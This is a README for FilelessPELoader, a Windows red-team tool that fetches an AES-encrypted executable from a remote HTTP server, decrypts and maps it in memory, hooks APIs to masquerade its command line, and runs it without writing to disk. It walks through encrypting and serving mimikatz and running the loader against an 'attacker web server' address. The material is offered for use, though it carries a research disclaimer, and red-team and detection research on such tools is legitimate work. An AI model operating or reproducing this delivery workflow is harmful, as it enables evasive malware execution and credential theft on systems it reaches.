# FilelessPELoader

![License](https://img.shields.io/badge/license-MIT-blue.svg)
![Language](https://img.shields.io/badge/language-C%2B%2B-red.svg)
![Platform](https://img.shields.io/badge/platform-Windows-lightgrey.svg)

FilelessPELoader is a Windows tool for research and red-team exercises that downloads an
**AES-encrypted PE (Portable Executable) over HTTP**, decrypts it **entirely in memory**, maps it
into the current process, repairs its Import Address Table (IAT), and transfers execution to its
entry point — **without ever writing the payload to disk**.

> ⚠️ **Disclaimer:** This project is provided for educational purposes, authorized security
> testing, and malware research only. The authors assume no responsibility for misuse. Only run
> this against systems you own or have explicit permission to test.

---

## Table of Contents

- [How It Works](#how-it-works)
- [Features](#features)
- [Project Structure](#project-structure)
- [Requirements](#requirements)
- [Building](#building)
- [Usage](#usage)
  - [Step 1 — Encrypt the Payload (Python)](#step-1--encrypt-the-payload-python)
  - [Step 2 — Serve the Encrypted Payload](#step-2--serve-the-encrypted-payload)
  - [Step 3 — Run the Loader](#step-3--run-the-loader)
- [Example Session](#example-session)
- [Technical Details](#technical-details)
- [References](#references)
- [License](#license)

---

## How It Works

```
┌──────────────┐   AES encrypt    ┌──────────────┐
│  payload.exe │ ───────────────► │ cipher.bin   │
└──────────────┘     aes.py      │ key.bin      │
                                 └──────┬───────┘
                                        │ HTTP GET (WinHTTP)
                                        ▼
                                 ┌──────────────┐
                                 │  attacker    │
                                 │  web server  │
                                 └──────┬───────┘
                                        │ encrypted PE + key (memory only)
                                        ▼
              ┌────────────────────────────────────────────┐
              │            FilelessPELoader.exe            │
              │  1. Fetch ciphertext & key via WinHTTP     │
              │  2. Decrypt in-memory with WinCrypt (CAPI) │
              │  3. Map PE sections with VirtualAlloc      │
              │  4. Fix IAT / hook cmdline & exit APIs     │
              │  5. Execute entry point (no disk writes)   │
              └────────────────────────────────────────────┘
```

1. **Encryption stage (`aes.py`)** – a Python script reads any file, encrypts it with
   AES-256-CBC (key derived via SHA-256, PKCS7 padding) and drops `cipher.bin` and `key.bin`.
2. **Delivery stage** – the two blobs are hosted on any static HTTP server.
3. **Loading stage (`FilelessPELoader.cpp`)** – the C++ loader fetches both files over HTTP using
   WinHTTP, decrypts the payload in memory with the Windows CryptoAPI, manually maps the PE
   image, resolves imports, and jumps to the entry point.

## Features

- **Fully fileless** – the decrypted PE never touches disk; it lives only in process memory.
- **Remote retrieval** – payload and key are pulled from an HTTP server via WinHTTP.
- **AES decryption in memory** – uses `CryptAcquireContext` / `CryptDeriveKey` / `CryptDecrypt`
  (SHA-256-derived AES-256-CBC key, matching the Python encryptor).
- **Manual PE mapping** – parses DOS/NT headers, allocates the preferred image base
  (unmapping conflicting modules first), copies headers and sections, and applies relocations
  when a base-relocation directory is present.
- **IAT repair** – resolves imported functions by name or ordinal with `LoadLibraryA` +
  `GetProcAddress`.
- **API hooking inside the loaded PE** – when enabled, imports such as `GetCommandLineA/W`,
  `__getmainargs`, `__wgetmainargs`, `__p___argc/argv/wargv`, `exit`, and `ExitProcess` are
  redirected to custom handlers, allowing command-line masquerading and stealthy thread exit.
- **Entry-point execution without `CreateThread`** – the loader invokes the mapped entry point
  through `EnumThreadWindows`.

## Project Structure

```
.
├── aes.py                       # Python AES-256-CBC payload encryptor
├── FilelessPELoader/
│   ├── FilelessPELoader.sln     # Visual Studio solution
│   ├── FilelessPELoader.vcxproj # VS project (v142 toolset, Unicode)
│   └── FilelessPELoader.cpp     # Loader source (fetch → decrypt → map → run)
├── mimikatz.exe                 # Sample payload used in the demo screenshots
├── LICENSE                      # MIT License
└── README.md
```

## Requirements

### Target (running the loader)

- Windows x64
- Libraries linked automatically via pragmas: `crypt32.lib`, `winhttp.lib`, `ntdll.lib`

### Build environment

- Visual Studio 2019 (or later) with the **Desktop development with C++** workload
  (platform toolset `v142`, Windows SDK 10.0)

### Encryption host (running `aes.py`)

- Python 3.x
- `pycryptodome` / `pycryptodomex` (provides `Crypto.Cipher.AES`)
- `hashlib` (standard library)

```bash
pip install pycryptodome pycryptodomex
```

## Building

### Using Visual Studio

1. Open `FilelessPELoader/FilelessPELoader.sln`.
2. Select the desired configuration (e.g. **Release / x64**).
3. Build → **Build Solution** (`F7`).
4. The binary is produced under `FilelessPELoader/x64/Release/FilelessPELoader.exe`.

### Using the Developer Command Prompt

```bat
cd FilelessPELoader
msbuild FilelessPELoader.sln /p:Configuration=Release /p:Platform=x64
```

## Usage

### Step 1 — Encrypt the Payload (Python)

Encrypt the PE you want to deliver (for example the bundled sample `mimikatz.exe`):

```bash
python aes.py mimikatz.exe
```

This writes two files into the current directory:

| File         | Contents                                  |
|--------------|-------------------------------------------|
| `cipher.bin` | AES-encrypted payload                     |
| `key.bin`    | Random 16-byte key (hashed with SHA-256)  |

### Step 2 — Serve the Encrypted Payload

Host `cipher.bin` and `key.bin` on any HTTP server reachable from the target, e.g.:

```bash
python3 -m http.server 8080 --directory /path/to/cipher.bin/key.bin/parent
```

### Step 3 — Run the Loader

```text
FilelessPELoader.exe <Host> <Port> <CipherResource> <KeyResource>
```

| Argument          | Description                                        |
|-------------------|----------------------------------------------------|
| `<Host>`          | IP or hostname of the HTTP server                  |
| `<Port>`          | TCP port of the HTTP server                        |
| `<CipherResource>`| URL path of the encrypted PE (e.g. `cipher.bin`)   |
| `<KeyResource>`   | URL path of the key file (e.g. `key.bin`)          |

Example:

```bat
FilelessPELoader.exe 192.168.1.10 8080 cipher.bin key.bin
```

The loader will:

1. Download the AES-encrypted PE from `http://192.168.1.10:8080/cipher.bin`
2. Download the key from `http://192.168.1.10:8080/key.bin`
3. Decrypt the PE in memory
4. Map and execute it — nothing is written to disk

### Example Session

![CipherKey](https://raw.githubusercontent.com/illegal-instruction-co/FilelessPELoader/main/assets/1.png)

![filelessremotepe](https://raw.githubusercontent.com/illegal-instruction-co/FilelessPELoader/main/assets/2.png)

## Technical Details

### Encryption (`aes.py`)

- A random 16-byte key is generated with `os.urandom(16)`.
- The key is stretched with `SHA-256` to produce the AES-256 key material.
- Mode: **AES-CBC** with a zero IV (`16 * b'\x00'`) and **PKCS7** padding.
- Both the ciphertext and raw key are dropped to files for hosting.

### Decryption & Loading (`FilelessPELoader.cpp`)

| Stage | Implementation |
|-------|----------------|
| Fetch | WinHTTP (`WinHttpOpen` → `WinHttpOpenRequest` → `WinHttpReadData`) |
| Decrypt | CryptoAPI: `CryptAcquireContextW(PROV_RSA_AES)` → `CryptCreateHash(CALG_SHA_256)` → `CryptHashData` → `CryptDeriveKey(CALG_AES_256)` → `CryptDecrypt` |
| Map | `VirtualAlloc` at preferred ImageBase (after `NtUnmapViewOfSection`), fallback allocation + relocations |
| Imports | Manual IAT walk resolving by name/ordinal; selected APIs redirected to hooks |
| Execute | `EnumThreadWindows(0, (WNDENUMPROC)EntryPoint, 0)` |

Notes & current limitations:

- The IV is all zeros and the same key bytes drive both sides; treat this as a proof-of-concept
  crypto scheme, not production-grade secrecy.
- The loader is built as a Unicode, console application; the sample project targets x64.
- The payload must be a valid PE with sane headers; corrupted images cause the loader to exit.

## References

- [aplyc1a/PEMemoryLoader](https://github.com/aplyc1a/PEMemoryLoader)
- Microsoft Docs: [WinHTTP](https://learn.microsoft.com/en-us/windows/win32/http/about),
  [CryptoAPI](https://learn.microsoft.com/en-us/windows/win32/seccrypto/cryptography-functions),
  [PE Format](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)

## License

Distributed under the **MIT License**. See [LICENSE](LICENSE) for more information.

## Acknowledgements

- Copyright (c) 2023 SAAD AHLA
- Inspired by the works listed in [References](#references).
